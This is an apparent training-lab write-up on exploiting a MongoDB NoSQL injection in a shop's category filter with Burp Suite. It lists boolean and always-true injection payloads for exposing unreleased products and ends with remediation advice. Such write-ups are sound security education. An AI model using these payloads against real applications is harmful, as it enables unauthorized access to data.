# Lab: Detecting NoSQL Injection

**Difficulty:** APPRENTICE  
**Status:** Solved

## Objective

Exploit a MongoDB NoSQL injection vulnerability in the product category filter to display unreleased products.

## Steps

1. Open the lab in Burp Browser and click a product category.
2. Navigate to **Proxy > HTTP history** and send the category filter request to Burp Repeater.
3. Test a single quote (`'`) in the category parameter. Observe the JavaScript syntax error.
4. Test the following payload to check whether server-side injection is possible:

```text
Gifts'+'
```

5. Test boolean conditions to identify how the application processes injected input.

**False condition:**
```text
Gifts' && 0 && 'x
```
Result: No products are returned.

**True condition:**
```text
Gifts' && 1 && 'x
```
Result: Products from the Gifts category are returned.

6. Use an always-true condition to bypass the category restriction:

```text
Gifts'||1||'
```

7. URL-encode the payload using `Ctrl + U` in Burp Repeater.
8. Right-click the response and select **Show response in browser**.
9. Copy the URL and open it in Burp Browser. Verify that unreleased products are displayed.

## Payloads

| Purpose | Payload |
|---|---|
| Syntax testing | `'` |
| Valid expression | `Gifts'+'` |
| False condition | `Gifts' && 0 && 'x` |
| True condition | `Gifts' && 1 && 'x` |
| Always true | `Gifts'||1||'` |

## Key Findings

- **Database:** MongoDB
- **Vulnerability:** NoSQL Injection
- **Injection Type:** JavaScript expression injection
- **Impact:** Unauthorized access to unreleased products.
- Boolean conditions can be used to identify and manipulate query behavior.

## Remediation

- Validate and sanitize user input.
- Avoid dynamically constructing database queries from untrusted input.
- Use safe query construction.
- Restrict JavaScript execution in database queries where possible.
- Apply least-privilege database permissions.
